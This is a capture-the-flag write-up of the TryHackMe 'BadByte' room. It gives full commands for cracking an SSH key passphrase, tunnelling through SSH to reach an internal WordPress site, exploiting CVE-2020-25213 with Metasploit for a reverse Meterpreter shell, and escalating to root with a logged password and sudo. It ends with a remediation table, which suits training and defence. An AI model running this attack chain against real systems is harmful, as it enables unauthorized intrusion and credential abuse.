# TryHackMe — BadByte

**Platform:** TryHackMe
**Difficulty:** Medium
**OS:** Linux
**Skills:** Anonymous FTP enumeration, SSH key passphrase cracking, SSH dynamic/local port forwarding (SOCKS proxy + proxychains), internal web service discovery, WordPress File Manager unauthenticated RCE (CVE-2020-25213), credential discovery via `bash.log`, password pattern guessing, sudo privilege escalation

> This writeup redacts/partially masks credential values, keeping the method visible without handing over the room's answers directly.

## Summary

BadByte is a medium-rated Linux room that places particular emphasis on pivoting and tunneling. Anonymous FTP leaks an encrypted SSH private key and a username; cracking the key's passphrase provides SSH access. From there, a web service bound only to the target's loopback interface is reached by chaining SOCKS5 dynamic port forwarding (to discover it) with direct local port forwarding (to actually browse it), revealing a vulnerable WordPress File Manager plugin exploited for a shell. Root is obtained by finding a password accidentally logged to a bash history-style log file, adjusting it slightly based on an obvious pattern, and using it against a permissive sudo rule.

## Enumeration

### Nmap

```
22/tcp    open  ssh
30024/tcp open  ftp
```

### Anonymous FTP

```bash
ftp <target-ip> -P 30024
# Name: anonymous
```

Two files were available: `id_rsa` and `note.txt`. The note disclosed a username, **`errorcauser`**, and indicated the private key belonged to them.

### Cracking the SSH Key

The downloaded key was encrypted with a passphrase. It was converted for cracking and run against `rockyou.txt`:

```bash
ssh2john id_rsa > hash.txt
john hash.txt --wordlist=/usr/share/wordlists/rockyou.txt
```

This recovered the passphrase:

```
cupcake
```

## Initial Access

```bash
chmod 600 id_rsa
ssh -i id_rsa errorcauser@<target-ip>
```

Using the username, decrypted key, and recovered passphrase together provided a shell as **`errorcauser`**.

### Discovering an Internal Web Service

With SSH access established, the target's internal (loopback-bound) services were explored by first setting up a **SOCKS5 dynamic port forward** through the SSH session:

```bash
ssh -D 1337 -i id_rsa errorcauser@<target-ip>
```

With `proxychains` configured to route through `127.0.0.1:1337`, an internal port scan was run **through the tunnel**, targeting the box's own loopback interface:

```bash
proxychains nmap -sT 127.0.0.1
```

This confirmed a web server listening on port 80, bound only to loopback (and therefore invisible from the outside).

### Reaching the Internal Web Server

Rather than browsing through the SOCKS proxy (which works but can be slow/unreliable for a full site), a dedicated **local port forward** was set up instead, mapping the target's loopback port 80 directly to the attacker's local port 80:

```bash
sudo ssh -i id_rsa -L 80:127.0.0.1:80 errorcauser@<target-ip>
```

Browsing `http://127.0.0.1` on the attacker machine now rendered the internal site directly — a **WordPress** installation.

### Vulnerability Identification

```bash
nmap -p 80 -vv --script http-wordpress-enum --script-args type="plugins",search-limit=1500 127.0.0.1
```

This identified two installed plugins with known vulnerabilities:

```
duplicator 1.3.26
wp-file-manager 6.0
```

Research confirmed the **WP File Manager** plugin was vulnerable to **CVE-2020-25213**, an unauthenticated remote code execution bug arising from the plugin's bundled `elFinder` connector renaming uploaded files in a way that allows a malicious PHP file to be uploaded and then directly accessed, bypassing the intended file-type restrictions.

### Exploitation

A ready-made Metasploit module exists for this vulnerability:

```
msfconsole
search wp-file-manager
use exploit/multi/http/wp_file_manager_rce
set RHOSTS 127.0.0.1
set LHOST <attacker-ip>
run
```

This returned a Meterpreter session. Dropping to a standard shell and upgrading it:

```
shell
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

`user.txt` was located and retrieved from the relevant user's home directory.

## Privilege Escalation

### Finding a Logged Password

Searching for files owned by the account running the CMS (`cth`):

```bash
find / -type f -user cth -exec ls {} + 2>/dev/null
```

This surfaced `/var/log/bash.log` — a non-standard log file capturing shell command history (or similar activity) that had inadvertently recorded a password in plaintext:

```
G00dP@$sw0rd2020
```

### Pattern-Based Password Adjustment

Testing this exact string against the target account's sudo access failed. Recognizing the trailing year as a likely rotation pattern, the password was tried again with the year incremented:

```
G00dP@$sw0rd2021
```

### Exploitation

```bash
sudo -l
```

confirmed the account could run any command via sudo. A root shell was obtained directly:

```bash
sudo /bin/bash -p
```

`root.txt` was retrieved from `/root/root.txt`, confirming full compromise.

## Key Takeaways & Remediation

| Vulnerability | Root Cause | Fix |
|---|---|---|
| Anonymous FTP exposing an SSH private key | Sensitive key material was left accessible to any anonymous FTP user | Disable anonymous FTP entirely; never store private keys on a shared or publicly accessible service |
| Weak SSH key passphrase | The key's passphrase was present in common wordlists | Use strong, high-entropy passphrases for private key protection |
| Internal web service reachable via SSH tunneling | A loopback-bound service was assumed safe from external access, but any account with SSH access can tunnel to it | Treat "localhost only" binding as a convenience, not a security boundary; apply authentication and patch management to internal services the same as external ones |
| CVE-2020-25213 (WP File Manager RCE) | An outdated, vulnerable plugin allowed unauthenticated file upload and execution | Keep all WordPress plugins patched and remove unused/vulnerable ones promptly |
| Plaintext password in a log file | A password was inadvertently written to a readable log file | Avoid logging sensitive input; restrict log file permissions; rotate any credential that may have been logged |
| Predictable password rotation pattern | The password simply incremented a trailing year each rotation | Avoid predictable password rotation schemes; enforce genuinely random password changes rather than incremental patterns |
| Overly permissive sudo rule | The compromised account could run any command as root via sudo | Apply least privilege — scope sudo rules to only the specific commands actually required |

## Tools Used

- `nmap` — port/service scanning (direct and via proxychains)
- `ftp` — anonymous FTP enumeration
- `ssh2john` + John the Ripper — SSH key passphrase cracking
- `ssh` — remote access, dynamic (SOCKS) and local port forwarding
- `proxychains` — routing scans through the SSH SOCKS tunnel
- Metasploit (`exploit/multi/http/wp_file_manager_rce`) — CVE-2020-25213 exploitation
- `find` — locating files by owner for credential hunting
- `sudo` — final privilege escalation
